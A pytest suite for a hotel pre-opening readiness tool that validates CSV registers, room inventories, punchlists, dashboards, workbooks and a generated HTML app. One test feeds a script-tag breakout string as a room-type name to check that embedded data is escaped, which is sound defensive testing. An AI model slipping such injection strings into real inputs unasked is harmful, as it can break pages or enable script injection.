"""Tests for por_tool. Run: python -m pytest tools/pre-opening-readiness -q"""
import base64
import csv
import datetime as dt
import hashlib
import json
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

HERE = Path(__file__).parent
sys.path.insert(0, str(HERE))
import por_tool as t  # noqa: E402

REPO = HERE.parent.parent
PKG = REPO / "16_FDG_Building_Plant_Operations_Intelligence_System (FBPOIS)" / "07_Pre_Opening_Readiness" / "Grand_Summit"


@pytest.fixture
def pkg(tmp_path):
    dst = tmp_path / "pkg"
    # without a real room list, so sample-mode tests hold even after MD-012 lets Room_Inventory.csv into the package
    shutil.copytree(PKG, dst, ignore=shutil.ignore_patterns("*.md", "*.xlsx", "Room_Inventory.csv"))
    return dst


def edit(pkg, rel, row_id, **changes):
    p = pkg / rel
    with p.open(newline="", encoding="utf-8") as f:
        rows = list(csv.DictReader(f))
        header = list(rows[0].keys())
    col = t.REGISTERS[rel][0]
    hit = [r for r in rows if r[col] == row_id]
    assert hit, row_id
    hit[0].update(changes)
    with p.open("w", newline="", encoding="utf-8") as f:
        w = csv.DictWriter(f, header, lineterminator="\n")
        w.writeheader()
        w.writerows(rows)


def append(pkg, rel, row):
    p = pkg / rel
    with p.open(newline="", encoding="utf-8") as f:
        header = next(csv.reader(f))
    with p.open("a", newline="", encoding="utf-8") as f:
        csv.DictWriter(f, header, lineterminator="\n").writerow(row)


def errors(pkg):
    return t.validate(pkg).errors


# ---------- the committed baseline itself
def test_committed_baseline_passes():
    res = t.validate(PKG)
    assert res.errors == []


def test_baseline_makes_no_completion_claims():
    rows = t.load(PKG)[t.MRR]
    assert all(r["status"] not in ("Accepted", "For Acceptance") for r in rows)
    assert all(r["evidence_class"] not in ("Verified fact", "Verified complete", "Accepted") for r in rows)
    assert all(r["risk_rating"] == "Unassessed" for r in rows)
    assert all(not r["target_date"] and not r["planned_start"] for r in rows)  # no invented dates


def test_brief_gap_ids_present():
    ids = {g["gap_id"] for g in t.load(PKG)[t.GAPS]}
    assert {f"IG-{i:03d}" for i in range(1, 25)} <= ids


# ---------- negative tests: the checker must catch each defect
def test_duplicate_id(pkg):
    append(pkg, t.MRR, {"item_id": "GS-WS01-CON-001", "workstream": "WS-01", "status": "Not Started", "evidence_class": "Proposal",
                        "risk_rating": "Unassessed", "blocker_candidate": "No", "date_basis": "Not Set"})
    assert any("duplicate id 'GS-WS01-CON-001'" in e for e in errors(pkg))


def test_bad_status(pkg):
    edit(pkg, t.MRR, "GS-WS01-CON-001", status="Done")
    assert any("status='Done'" in e for e in errors(pkg))


def test_dangling_dependency(pkg):
    edit(pkg, t.MRR, "GS-WS01-CON-002", dependency_ids="GS-WS01-CON-999")
    assert any("GS-WS01-CON-999" in e for e in errors(pkg))


def test_dangling_gap_link(pkg):
    edit(pkg, t.MRR, "GS-WS01-CON-002", gap_refs="IG-999")
    assert any("IG-999" in e for e in errors(pkg))


def test_accepted_without_evidence(pkg):
    edit(pkg, t.MRR, "GS-WS01-CON-005", status="Accepted")
    e = errors(pkg)
    assert any("requires evidence_reference" in x for x in e)
    assert any("Accepted requires approver" in x or "Accepted requires actual_completion_date" in x for x in e)


def test_accepted_with_full_record_passes(pkg):
    edit(pkg, t.MRR, "GS-WS01-CON-005", status="Accepted", evidence_class="Accepted", evidence_reference="INSP-001 rev A p.2",
         actual_completion_date="2026-12-10")
    assert errors(pkg) == []


def test_verified_fact_needs_evidence(pkg):
    edit(pkg, t.MRR, "GS-WS02-UTL-001", evidence_class="Verified fact")
    assert any("requires evidence_reference" in e for e in errors(pkg))


def test_unlabelled_date(pkg):
    edit(pkg, t.MRR, "GS-WS01-CON-001", target_date="2026-12-15")
    assert any("date_basis is 'Not Set'" in e for e in errors(pkg))


def test_labelled_provisional_date_ok(pkg):
    edit(pkg, t.MRR, "GS-WS01-CON-001", target_date="2026-12-15", date_basis="Provisional")
    assert errors(pkg) == []


def test_non_iso_date(pkg):
    edit(pkg, t.MRR, "GS-WS01-CON-001", target_date="15/12/2026", date_basis="Provisional")
    assert any("not an ISO date" in e for e in errors(pkg))


def test_cycle(pkg):
    edit(pkg, t.MRR, "GS-WS01-CON-001", dependency_ids="GS-WS01-CON-002")
    assert any("dependency cycle" in e for e in errors(pkg))


def test_workstream_coverage(pkg):
    p = pkg / t.MRR
    rows = [r for r in csv.DictReader(p.open(encoding="utf-8")) if r["workstream"] != "WS-12"]
    with p.open("w", newline="", encoding="utf-8") as f:
        w = csv.DictWriter(f, rows[0].keys(), lineterminator="\n"); w.writeheader(); w.writerows(rows)
    assert any("WS-12 has no readiness items" in e for e in errors(pkg))


def test_resolved_gap_needs_evidence(pkg):
    edit(pkg, t.GAPS, "IG-001", status="Resolved")
    assert any("Resolved requires" in e for e in errors(pkg))


def test_risk_rated_before_method(pkg):
    edit(pkg, "07_Compliance-and-Risk/Master_Risk_and_Issue_Register.csv", "R-001", initial_rating="Critical")
    assert any("before the risk method" in e for e in errors(pkg))


def test_critical_path_without_logic(pkg):
    edit(pkg, "08_Schedule-and-Reporting/Integrated_Master_Timeline.csv", "TL-003", critical_path="Yes")
    assert any("critical_path=Yes" in e for e in errors(pkg))


TL = "08_Schedule-and-Reporting/Integrated_Master_Timeline.csv"


def test_timeline_asymmetric_link(pkg):
    edit(pkg, TL, "TL-120", predecessor_ids="TL-118;TL-101")
    assert any("does not list TL-120 as successor" in e for e in errors(pkg))


def test_timeline_successor_before_predecessor(pkg):
    edit(pkg, TL, "TL-160", planned_start="2026-12-01")
    assert any("before predecessor TL-157" in e for e in errors(pkg))


def test_timeline_cycle(pkg):
    edit(pkg, TL, "TL-101", predecessor_ids="TL-115", successor_ids="TL-103;TL-104;TL-115")
    edit(pkg, TL, "TL-115", successor_ids="TL-116;TL-151;TL-101")
    assert any("timeline: dependency cycle" in e for e in errors(pkg))


def test_timeline_activities_link_to_mrr():
    rows = t.load(PKG)[TL]
    acts = [r for r in rows if r["activity_id"] >= "TL-100"]
    assert len(acts) >= 40 and all(r["mrr_item_ids"] for r in acts)
    assert all(r["critical_path"] == "Not calculated" and not r["duration_days"] for r in rows)


def test_package_authorized_without_authority(pkg):
    edit(pkg, "09_Phased-Opening-and-Handover/Phased_Opening_Release_Register.csv", "PKG-A-C5", status="Authorized")
    e = errors(pkg)
    assert any("requires evidence_reference and assessed_by" in x for x in e)
    assert any("Authorized requires authorized_by" in x for x in e)


def test_same_person_all_roles_warns(pkg):
    edit(pkg, t.MRR, "GS-WS01-CON-001", responsible_party="X", verifier="X", approver="X")
    assert any("responsible = verifier = approver" in w for w in t.validate(pkg).warnings)


# ---------- dashboard
def test_dashboard_counts_unknown_separately(pkg):
    m = t.metrics(pkg, dt.date(2026, 11, 30))
    assert m["accepted"] == 0
    assert m["applicable"] == m["total"]
    assert sum(m["bands"].values()) == m["applicable"]
    assert m["bands"]["Unknown (Not Provided / TBC)"] > 0


def test_dashboard_excludes_not_applicable_and_counts_overdue(pkg):
    edit(pkg, t.MRR, "GS-WS12-PRC-003", status="Not Applicable", evidence_reference="MD-0xx rationale")
    edit(pkg, t.MRR, "GS-WS01-CON-001", target_date="2026-12-01", date_basis="Provisional")
    m = t.metrics(pkg, dt.date(2026, 12, 5))
    assert m["excluded"] == 1 and m["applicable"] == m["total"] - 1
    assert m["overdue"] == 1


# ---------- workbook (formulas recalculated by LibreOffice when available)
def test_workbook_formulas_match_python(pkg, tmp_path):
    openpyxl = pytest.importorskip("openpyxl")
    edit(pkg, t.MRR, "GS-WS01-CON-005", status="Accepted", evidence_class="Accepted", evidence_reference="INSP-001",
         actual_completion_date="2026-12-10")
    out = tmp_path / "wb.xlsx"
    t.workbook(pkg, out)
    soffice = shutil.which("soffice")
    if not soffice:
        pytest.skip("LibreOffice not installed; formulas built but not recalculated")
    conv = tmp_path / "conv"
    subprocess.run([soffice, "--headless", "--convert-to", "xlsx", "--outdir", str(conv), str(out)],
                   check=True, capture_output=True, timeout=120)
    ws = openpyxl.load_workbook(conv / "wb.xlsx", data_only=True)["Dashboard"]
    vals = {ws.cell(r, 1).value: ws.cell(r, 2).value for r in range(5, 13)}
    m = t.metrics(pkg)
    assert vals["Applicable readiness requirements"] == m["applicable"]
    assert vals["Accepted"] == m["accepted"] == 1
    assert vals["Open"] == m["open"]
    assert vals["Open opening-blocker candidates"] == m["blockers_open"]


def test_cli_exit_codes(pkg):
    assert t.main(["validate", str(pkg)]) == 0
    edit(pkg, t.MRR, "GS-WS01-CON-001", status="Done")
    assert t.main(["validate", str(pkg)]) == 1


# ---------- contractor pre-punchlist (GS-POM-005-A)
AREA = {"area_id": "GS-AREA-L05-GRM", "building": "Grand Summit", "floor_zone": "L05", "area_description": "test floor",
        "completion_status": "Reported complete", "status": "For Inspection", "mrr_item_id": "GS-WS01-CON-013"}
GOOD_SIR = {"sir_id": "SIR-001", "area_id": "GS-AREA-L05-GRM", "area_types": "GEN;GRM;GRB", "checklist_rev": "Rev 0",
            "items_total": "61", "items_pass": "58", "items_fail": "0", "items_na": "3", "open_hold_points": "0",
            "internal_snags_open": "0", "inspected_by_contractor": "Contractor QA/QC", "contractor_qaqc_signoff": "Contractor PM",
            "inspection_date": "2026-12-20", "status": "Signed", "evidence_reference": "SIR-001 pack"}
GOOD_RFPI = {"rfpi_id": "RFPI-001", "area_id": "GS-AREA-L05-GRM", "sir_refs": "SIR-001", "docs_complete": "Yes",
             "access_confirmed": "Yes", "submitted_by": "Contractor PM", "submission_date": "2026-12-21",
             "reviewed_by": "Project Management", "review_date": "2026-12-22", "status": "Inspected",
             "inspection_date": "2026-12-23", "punch_items_raised": "1"}
GOOD_PL = {"punch_id": "PL-0001", "rfpi_ref": "RFPI-001", "area_id": "GS-AREA-L05-GRM", "location_detail": "Room bathroom",
           "discipline": "PLMB", "check_ref": "PPC-GRB-009", "description": "Silicone gap at shower tray",
           "category": "C – Cosmetic/Finishing", "photo_before": "PL-0001-a.jpg", "raised_by": "Engineering",
           "raised_date": "2026-12-23", "date_basis": "Not Set", "status": "Open"}


def ppl(pkg, sir=None, rfpi=None, pl=None):
    append(pkg, t.TURNOVER, AREA)
    append(pkg, t.SIR, {**GOOD_SIR, **(sir or {})})
    append(pkg, t.RFPI, {**GOOD_RFPI, **(rfpi or {})})
    if pl is not False:
        append(pkg, t.PUNCH, {**GOOD_PL, **(pl or {})})
    return errors(pkg)


def test_library_covers_every_area_type_and_holds():
    lib = t.load(PKG)[t.PPC]
    assert {r["area_type"] for r in lib} == set(t.PPC_AREAS)
    assert all(r["acceptance_reference"] for r in lib)  # every check says where its criterion comes from
    assert any(r["hold_point"] == "Yes" for r in lib)


def test_valid_pre_punchlist_chain_passes(pkg):
    assert ppl(pkg) == []


def test_rfpi_rejected_when_self_inspection_has_open_hold_point(pkg):
    e = ppl(pkg, sir={"open_hold_points": "1", "items_pass": "57", "items_fail": "0", "items_na": "4"})
    assert any("E3" in x for x in e)


def test_rfpi_rejected_when_self_inspection_not_signed(pkg):
    assert any("E2" in x for x in ppl(pkg, sir={"status": "Draft"}))


def test_rfpi_needs_documents_and_review(pkg):
    e = ppl(pkg, rfpi={"docs_complete": "No", "reviewed_by": ""})
    assert any("E10" in x for x in e) and any("reviewed_by" in x for x in e)


def test_sir_counts_must_add_up(pkg):
    assert any("pass + fail" in x for x in ppl(pkg, sir={"items_pass": "50"}))


def test_returned_rfpi_needs_reason(pkg):
    e = ppl(pkg, rfpi={"status": "Returned – Entry Criteria Not Met"}, pl=False)
    assert any("return_reason" in x for x in e)


def test_punch_against_uninspected_request_rejected(pkg):
    assert any("not been inspected" in x for x in ppl(pkg, rfpi={"status": "Accepted for Inspection", "inspection_date": ""}))


def test_verified_closed_needs_independent_verifier_and_photo(pkg):
    e = ppl(pkg, pl={"status": "Verified Closed", "rectified_by": "Tiler", "rectified_date": "2026-12-27",
                     "verified_by": "Tiler", "verified_date": "2026-12-28", "photo_after": ""})
    assert any("photo_after" in x for x in e) and any("cannot be the person" in x for x in e)


def test_category_a_cannot_be_deferred(pkg):
    e = ppl(pkg, pl={"category": "A – Safety/Critical", "status": "Deferred – Approved",
                     "deferral_authority": "GM", "deferral_reference": "MD-009"})
    assert any("cannot be deferred" in x for x in e)


def test_rfpi_cannot_close_with_open_punch(pkg):
    assert any("still open" in x for x in ppl(pkg, rfpi={"status": "Closed"}))


def test_unregistered_area_rejected(pkg):
    append(pkg, t.SIR, GOOD_SIR)
    assert any("GS-AREA-L05-GRM" in x and "not found" in x for x in errors(pkg))


def test_kit_ready_flag_recalculates(pkg, tmp_path):
    openpyxl = pytest.importorskip("openpyxl")
    doc = "03_Construction-and-Turnover/Pre-Punchlist/Document_Submission_Checklist.md"
    shutil.copy(PKG / doc, pkg / doc)  # fixture skips Markdown; the kit reads this one
    out = tmp_path / "kit.xlsx"
    t.kit(pkg, out)
    wb = openpyxl.load_workbook(out)
    assert set(t.PPC_AREAS) <= set(wb.sheetnames)
    assert {"Certificate", "RFPI", "Documents", "Punchlist_Log"} <= set(wb.sheetnames)
    assert wb["Documents"].max_row == 22  # D1..D21 read from the Markdown checklist
    soffice = shutil.which("soffice")
    if not soffice:
        pytest.skip("LibreOffice not installed")
    ws = wb["STR"]
    n = len([r for r in t.load(pkg)[t.PPC] if r["area_type"] == "STR"])
    results = {}
    for case, fill in (("all_pass", ["Pass"] * n), ("one_fail", ["Fail"] + ["Pass"] * (n - 1)),
                       ("hold_na_blank", [None] + ["Pass"] * (n - 1))):
        for i, v in enumerate(fill):
            ws.cell(row=9 + i, column=8).value = v  # cell(value=None) would not clear
        f = tmp_path / f"{case}.xlsx"
        wb.save(f)
        conv = tmp_path / f"conv_{case}"
        subprocess.run([soffice, "--headless", "--convert-to", "xlsx", "--outdir", str(conv), str(f)],
                       check=True, capture_output=True, timeout=120)
        c = openpyxl.load_workbook(conv / f.name, data_only=True)["STR"]
        results[case] = (c["C6"].value, c["F4"].value, c["D5"].value, c["F5"].value)
    assert results["all_pass"] == ("YES - may request", 0, 0, 0)
    assert results["one_fail"][0].startswith("NO") and results["one_fail"][1] == 1
    assert results["hold_na_blank"][0].startswith("NO") and results["hold_na_blank"][2] == 1 and results["hold_na_blank"][3] == 1


def test_google_sheets_script_self_test_and_no_secret():
    gs = (HERE / "google_sheets_sync.gs").read_text(encoding="utf-8")
    assert "const SYNC_KEY = 'CHANGE-ME-" in gs  # the public repo never carries a real key
    node = shutil.which("node")
    if not node:
        pytest.skip("node not installed")
    r = subprocess.run([node, str(HERE / "gas_sync_selftest.js")], capture_output=True, text=True, timeout=60)
    assert r.returncode == 0, r.stderr
    assert "PASS" in r.stdout


def test_app_has_backup_layers():
    html = t.app_html(PKG)
    for marker in ('id="snaps"', 'id="xlsxBtn"', 'id="gSync"', 'id="gPull"', '"snaps"', "script.google"):
        assert marker in html


def test_programme_dashboard_counts_match_registers():
    d = t.programme(PKG)
    data = t.load(PKG)
    assert d["applicable"] == len([r for r in data[t.MRR] if r["status"] not in t.EXCLUDED])
    assert sum(sum(a["n"]) for a in d["areas"]) == d["applicable"]  # every requirement in exactly one band and area
    assert len(d["reqs"]) == len(data["01_Source-Documents/Information_Request_List.csv"])
    assert d["counts"]["testsRun"] == 0  # 'Not Tested' is not a run
    assert all(len(p["c"]) == 5 for p in d["packages"].values())
    assert '"prog"' in t.app_html(PKG)


def test_app_demo_guestrooms_use_room_and_bathroom_checks():
    checks = [{"id": r["check_id"], "a": r["area_type"]} for r in t.load(PKG)[t.PPC]]
    rooms, rtypes = t._demo_guestrooms(checks)
    gr = {c["id"] for c in checks if c["a"] in ("GEN", "GRM", "GRB")}
    assert len(gr) == 61 and len(rooms) == 24
    assert all(r["id"].startswith("GS-AREA-SAMPLE-") and r["type"] == "GR" and r["rt"] in rtypes for r in rooms)
    assert all(set(r["res"]) <= gr for r in rooms)  # never a check outside GEN/GRM/GRB
    for r in rooms:  # typical N/A lines carry the room type's reason
        for cid, why in rtypes[r["rt"]]["na"].items():
            assert r["res"][cid] == {"v": "N/A", "note": why}
    fails = [cid for r in rooms for cid, v in r["res"].items() if v["v"] == "Fail"]
    assert fails.count("PPC-GRB-009") == 5  # a repeat failure for the dashboard to group


def test_app_embeds_library_and_runs(pkg, tmp_path):
    html = t.app_html(pkg)
    assert html.startswith("<!doctype html>") and "__DATA__" not in html
    lib = t.load(pkg)[t.PPC]
    assert f'"{lib[-1]["check_id"]}"' in html  # every check embedded
    assert "SAMPLE-HPR-01" in html
    frag = t.app_html(pkg, standalone=False)
    assert "<!doctype" not in frag
    try:
        from playwright.sync_api import sync_playwright
    except ImportError:
        pytest.skip("playwright not installed")
    out = tmp_path / "app.html"
    out.write_text(html, encoding="utf-8")
    errs = []
    with sync_playwright() as pw:
        b = pw.chromium.launch()
        pg = b.new_page(viewport={"width": 390, "height": 844})
        pg.on("pageerror", lambda e: errs.append(str(e)))
        pg.goto(out.as_uri())
        assert pg.evaluate("document.documentElement.scrollWidth") <= 390
        assert "readiness requirements accepted" in pg.text_content("#pVerdict")
        pg.click("#t-ov")
        assert "guestrooms" in pg.text_content("#kpis")
        pg.click("#t-check")
        assert "failed" in pg.text_content("#verdict")
        pg.click('[data-id="PPC-GEN-006"][data-v="Pass"]')
        pg.click('[data-id="PPC-HPR-014"][data-v="Pass"]')
        assert "hold points open" in pg.text_content("#verdict")
        pg.click("#t-punch")
        assert pg.locator('[data-go="defer"][data-i="0"]').count() == 0  # sample item 1 is category A
        b.close()
    assert errs == []


# ----------------------------------------------------------------- room inventory (IG-002)
ROOMS_HEAD = "room_no,floor,room_type_code,room_type_name,opening_package,accessible,connecting_to,notes\n"


def rooms_file(tmp_path, body, name="inv.csv"):
    p = tmp_path / name
    p.write_text(ROOMS_HEAD + body, encoding="utf-8")
    return p


GOOD_ROOMS = ("0501,L05,K,Deluxe King,A,No,0502,\n0502,L05,T,Deluxe Twin,A,no,0501,\n0503,L05,K,Deluxe King,,y,,\n"
              "0601,L06,STE,Corner Suite,B,,,\n")


def test_room_template_matches_reader_columns():
    head = (PKG / "05_Guestrooms-and-Facilities" / "Room_Inventory_Template.csv").read_text(encoding="utf-8").splitlines()[0]
    assert head.split(",") == t.ROOM_COLS


def test_rooms_good_inventory_summary(tmp_path):
    rows = t.read_rooms(rooms_file(tmp_path, GOOD_ROOMS))
    res = t.validate_rooms(rows)
    assert res.errors == [] and res.warnings == []
    s = t.rooms_summary(rows)
    assert s["rooms"] == 4 and s["floors"] == {"L05": 3, "L06": 1}
    assert s["types"] == {"K Deluxe King": 2, "STE Corner Suite": 1, "T Deluxe Twin": 1}
    assert s["accessible"] == 1 and s["accessible_unknown"] == 1 and s["connecting_rooms"] == 2
    assert s["package"] == {"Package A": 2, "Package B": 1, "not decided (MD-002)": 1}


@pytest.mark.parametrize("body,needle", [
    ("0501,L05,K,King,,,,\n0501,L05,K,King,,,,\n", "listed 2 times"),
    ("05 01,L05,K,King,,,,\n", "room_no"),
    ("0501,Level 5,K,King,,,,\n", "floor"),
    ("0501,L05,K,King,,,,\n0502,L05,K,Queen,,,,\n", "different names"),
    ("0501,L05,K,King,Z,,,\n", "opening_package"),
    ("0501,L05,K,King,,maybe,,\n", "accessible"),
    ("0501,L05,K,King,,,0999,\n", "not a room in the list"),
])
def test_rooms_bad_inventory_rejected(tmp_path, body, needle):
    res = t.validate_rooms(t.read_rooms(rooms_file(tmp_path, body)))
    assert any(needle in e for e in res.errors), res.errors


def test_rooms_missing_column_and_one_way_connection(tmp_path):
    p = tmp_path / "nofloor.csv"
    p.write_text("room_no,room_type_code\n0501,K\n", encoding="utf-8")
    assert any("missing column" in e and "floor" in e for e in t.validate_rooms(t.read_rooms(p)).errors)
    res = t.validate_rooms(t.read_rooms(rooms_file(tmp_path, "0501,L05,K,King,,,0502,\n0502,L05,K,King,,,,\n")))
    assert res.errors == [] and any("does not list 0501 back" in w for w in res.warnings)


def test_rooms_from_xlsx_keep_numbers_as_text(tmp_path):
    openpyxl = pytest.importorskip("openpyxl")
    wb = openpyxl.Workbook()
    ws = wb.active
    ws.append(["Room No", "Floor", "Room Type Code", "Room Type Name"])
    ws.append([501, "L05", "k", "Deluxe King"])
    ws.append([502.0, "L05", "K", "Deluxe King"])
    p = tmp_path / "inv.xlsx"
    wb.save(p)
    rows = t.read_rooms(p)
    assert [r["room_no"] for r in rows] == ["501", "502"] and rows[0]["room_type_code"] == "K"
    assert t.validate_rooms(rows).errors == []


def test_rooms_register_rows_validate_in_package(pkg, tmp_path):
    rows = t.read_rooms(rooms_file(tmp_path, GOOD_ROOMS))
    for rel, new in t.room_register_rows(rows).items():
        p = pkg / rel
        with p.open(newline="", encoding="utf-8") as f:
            header = next(csv.reader(f))
        assert list(new[0]) == header  # columns line up with the register
        with p.open("a", newline="", encoding="utf-8") as f:
            csv.DictWriter(f, header, lineterminator="\n").writerows(new)
    res = t.validate(pkg)
    assert res.errors == [], res.errors[:5]
    assert t.programme(pkg)["counts"]["rooms"] == 4 and t.programme(pkg)["counts"]["turnover"] == 4


def test_rooms_cli_rows_skip_registered(pkg, tmp_path, capsys):
    inv = rooms_file(tmp_path, GOOD_ROOMS)
    out = tmp_path / "rows"
    assert t.main(["rooms", str(pkg), str(inv), "--rows", str(out)]) == 0
    text = capsys.readouterr().out
    assert "PASS: 4 rooms on 2 floors" in text and "L05 3, L06 1" in text
    turn = out / "Construction_Turnover_Register.rows.csv"
    with turn.open(newline="", encoding="utf-8") as f:
        made = list(csv.DictReader(f))
    assert [r["area_id"] for r in made] == ["GS-AREA-L05-0501", "GS-AREA-L05-0502", "GS-AREA-L05-0503", "GS-AREA-L06-0601"]
    assert {r["completion_status"] for r in made} == {"Not Provided"}  # nothing reported yet, nothing invented
    with (pkg / t.TURNOVER).open("a", newline="", encoding="utf-8") as f:
        csv.DictWriter(f, list(made[0]), lineterminator="\n").writerow(made[0])
    assert t.main(["rooms", str(pkg), str(inv), "--rows", str(out)]) == 0
    assert "3 new rows, 1 already registered" in capsys.readouterr().out
    bad = rooms_file(tmp_path, "0501,L05,K,King,,,,\n0501,L05,K,King,,,,\n", "bad.csv")
    assert t.main(["rooms", str(pkg), str(bad)]) == 1


def test_app_built_from_inventory_has_no_sample_data(pkg, tmp_path):
    inv = rooms_file(tmp_path, GOOD_ROOMS)
    html = t.app_html(pkg, rooms=inv)
    assert '"id": "GS-AREA-SAMPLE-' not in html and '"sample": []' in html  # no sample area in the embedded data
    assert '"inventory": {"name": "inv.csv", "rooms": 4, "floors": 2}' in html
    for rid in ("GS-AREA-L05-0501", "GS-AREA-L06-0601"):
        assert f'"{rid}"' in html
    bad = rooms_file(tmp_path, "0501,L05,K,King,,,,\n0501,L05,K,King,,,,\n", "bad.csv")
    with pytest.raises(ValueError, match="listed 2 times"):
        t.app_html(pkg, rooms=bad)
    assert t.main(["app", str(pkg), str(tmp_path / "x.html"), "--rooms", str(bad)]) == 1
    assert t.main(["app", str(pkg), str(tmp_path / "x.html"), "--rooms", str(tmp_path / "typo.csv")]) == 2
    assert '"id": "GS-AREA-SAMPLE-' in t.app_html(pkg)  # without a room list the preview keeps its marked sample floors
    # an inventory build carries the preview's room types so phones can drop their invented N/A lines
    assert '"sampleRtypes": {"K": {"name": "Typical King"' in html


def test_package_room_inventory_is_picked_up(pkg):
    (pkg / t.ROOM_INVENTORY).write_text(ROOMS_HEAD + GOOD_ROOMS, encoding="utf-8")
    html = t.app_html(pkg)
    assert '"inventory": {"name": "Room_Inventory.csv", "rooms": 4' in html and '"id": "GS-AREA-SAMPLE-' not in html


def test_embedded_text_cannot_break_out_of_the_script(pkg, tmp_path):
    inv = rooms_file(tmp_path, "0501,L05,K,<!--<script></script>,A,No,,\n")
    html = t.app_html(pkg, rooms=inv)
    data = html.split("const DATA = ", 1)[1].split(";\n", 1)[0]
    assert "<" not in data  # every '<' in the data is <
    import json
    assert json.loads(data)["demo"]["rtypes"]["K"]["name"] == "<!--<script></script>"


def test_rooms_review_findings(tmp_path):
    # self-connection, ids that collide once floor and room are joined with '-'
    res = t.validate_rooms(t.read_rooms(rooms_file(tmp_path, "0501,L05,K,King,,,0501,\n5-01,L0,K,King,,,,\n01,L0-5,K,King,,,,\n")))
    assert any("names the room itself" in e for e in res.errors)
    assert any("GS-AREA-L0-5-01 would be the id of" in e for e in res.errors)
    # a blank type name takes the name from the other rows everywhere, with a warning
    rows = t.read_rooms(rooms_file(tmp_path, "0501,L05,K,Deluxe King,,,,\n0502,L05,K,,,,,\n", "names.csv"))
    res = t.validate_rooms(rows)
    assert res.errors == [] and any("1 row(s) have no room_type_name" in w for w in res.warnings)
    assert t.rooms_summary(rows)["types"] == {"K Deluxe King": 2}
    assert {r["area_description"] for r in t.room_register_rows(rows)[t.TURNOVER]} == {"Guestroom 0501 (Deluxe King)", "Guestroom 0502 (Deluxe King)"}
    assert t._inventory_guestrooms(rows)[1] == {"K": {"name": "Deluxe King", "na": {}}}
    # error rows point at the real line in the file even with blank separator rows
    p = tmp_path / "gaps.csv"
    p.write_text(ROOMS_HEAD + "0501,L05,K,King,,,,\n,,,,,,,\n0601,Level 6,K,King,,,,\n", encoding="utf-8")
    assert any(e.startswith("row 4 (room 0601)") for e in t.validate_rooms(t.read_rooms(p)).errors)


def test_rooms_unreadable_files_give_clear_errors(pkg, tmp_path, capsys):
    p = tmp_path / "excel.csv"  # Excel 'CSV (Comma delimited)' on Windows: cp1252
    p.write_bytes((ROOMS_HEAD + "0501,L05,K,Caf\xe9 King – sea view,,,,\n").encode("cp1252"))
    rows = t.read_rooms(p)
    assert rows[0]["room_type_name"] == "Café King – sea view"
    for name, data, needle in (("old.xls", b"\xd0\xcf\x11\xe0", "old Excel format"), ("renamed.xlsx", b"room_no,floor\n", "not a readable .xlsx")):
        q = tmp_path / name
        q.write_bytes(data)
        with pytest.raises(t.RoomListError, match=needle):
            t.read_rooms(q)
        assert t.main(["rooms", str(pkg), str(q)]) == 1
        assert needle in capsys.readouterr().out


def test_rooms_xlsx_zero_padded_format_and_number_warning(tmp_path):
    openpyxl = pytest.importorskip("openpyxl")
    wb = openpyxl.Workbook()
    ws = wb.active
    ws.append(["room_no", "floor", "room_type_code", "room_type_name", "opening_package", "accessible", "connecting_to"])
    ws.append([501, "L05", "K", "King", None, None, 502])
    ws.append([502, "L05", "K", "King", None, None, 501])
    for row in ws.iter_rows(min_row=2):
        row[0].number_format = row[6].number_format = "0000"
    ws.append([601, "L06", "K", "King"])  # plain number cell: zeros may be lost
    p = tmp_path / "fmt.xlsx"
    wb.save(p)
    rows = t.read_rooms(p)
    assert [r["room_no"] for r in rows] == ["0501", "0502", "601"] and rows[0]["connecting_to"] == "0502"
    res = t.validate_rooms(rows)
    assert res.errors == [] and any("number cell in 1 row(s) (e.g. 601)" in w for w in res.warnings)


def test_deferral_blocked_until_md009_decided(pkg):
    e = ppl(pkg, pl={"category": "B – Functional", "status": "Deferred – Approved",
                     "deferral_authority": "site PM", "deferral_reference": "verbal"})
    assert any("until management decides the residual-defect process (MD-009)" in x for x in e)
    assert not any(d["made"] for d in t.programme(pkg)["decisions"] if d["id"] == "MD-009")
    edit(pkg, t.DECISIONS, "MD-009", status="Decided", decision="Residual-defect process adopted (test)",
         decided_by="General Manager (test)", decision_date="2026-12-01")
    e = ppl(pkg, pl={"category": "B – Functional", "status": "Deferred – Approved",
                     "deferral_authority": "GM", "deferral_reference": "MD-009"})
    assert not any("MD-009" in x for x in e)
    assert any(d["made"] for d in t.programme(pkg)["decisions"] if d["id"] == "MD-009")


# ----------------------------------------------------------------- P5: reusable instance (POR-08)
def scaffold(tmp_path, code="HX", name="Harbour Test", fill=True):
    dest = tmp_path / code
    assert t.main(["init", str(dest), "--from", str(PKG), "--code", code, "--name", name]) == 0
    if fill:  # one minimal readiness item per workstream, under the new prefix
        for ws in t.WORKSTREAMS:
            stream = "PGM" if ws == "PGM" else f"WS{ws[3:]}"
            append(dest, t.MRR, {"item_id": f"{code}-{stream}-GEN-001", "workstream": ws, "requirement": "synthetic",
                                 "status": "Not Started", "evidence_class": "Open question", "risk_rating": "Unassessed",
                                 "blocker_candidate": "No", "date_basis": "Not Set"})
    return dest


def test_init_scaffolds_a_second_instance_under_its_own_prefix(tmp_path):
    dest = scaffold(tmp_path, fill=False)
    assert (dest / t.PROJECT_FILE).exists()
    data = t.load(dest)
    assert all(len(rows) == 0 for rel, rows in data.items() if rel != t.PPC)  # header only, nothing project-specific
    assert len(data[t.PPC]) == len(t.load(PKG)[t.PPC])                       # the generic checklist library
    assert all(r["mrr_item_id"] == "" for r in data[t.PPC])                  # GS MRR links blanked
    assert any("workstream WS-01 has no readiness items" in e for e in t.validate(dest).errors)
    dest = scaffold(tmp_path, code="HY", name="Hill Test")
    assert t.validate(dest).errors == []
    append(dest, t.MRR, {"item_id": "GS-WS01-CON-099", "workstream": "WS-01", "status": "Not Started",
                         "evidence_class": "Open question", "risk_rating": "Unassessed", "blocker_candidate": "No",
                         "date_basis": "Not Set"})
    assert any("GS-WS01-CON-099" in e and "does not match" in e for e in t.validate(dest).errors)
    assert t.validate(PKG).errors == [] and t.PROJECT["code"] == "GS"        # settings never leak between packages


def test_project_settings_are_checked(tmp_path):
    with pytest.raises(ValueError):
        t.project_settings("gs")
    with pytest.raises(ValueError):
        t.project_settings("HX", "x", colour="blue")
    dest = scaffold(tmp_path, fill=False)
    assert t.main(["init", str(dest), "--from", str(PKG), "--code", "HX", "--name", "again"]) == 2  # not empty
    (dest / t.PROJECT_FILE).write_text('{"code": "HX", "surprise": 1}', encoding="utf-8")
    with pytest.raises(ValueError, match="surprise"):
        t.load(dest)


def test_second_instance_outputs_use_its_code_and_name(tmp_path):
    dest = scaffold(tmp_path)
    html = t.app_html(dest)
    assert "Harbour Test" in html and "HX-AREA-SAMPLE-" in html
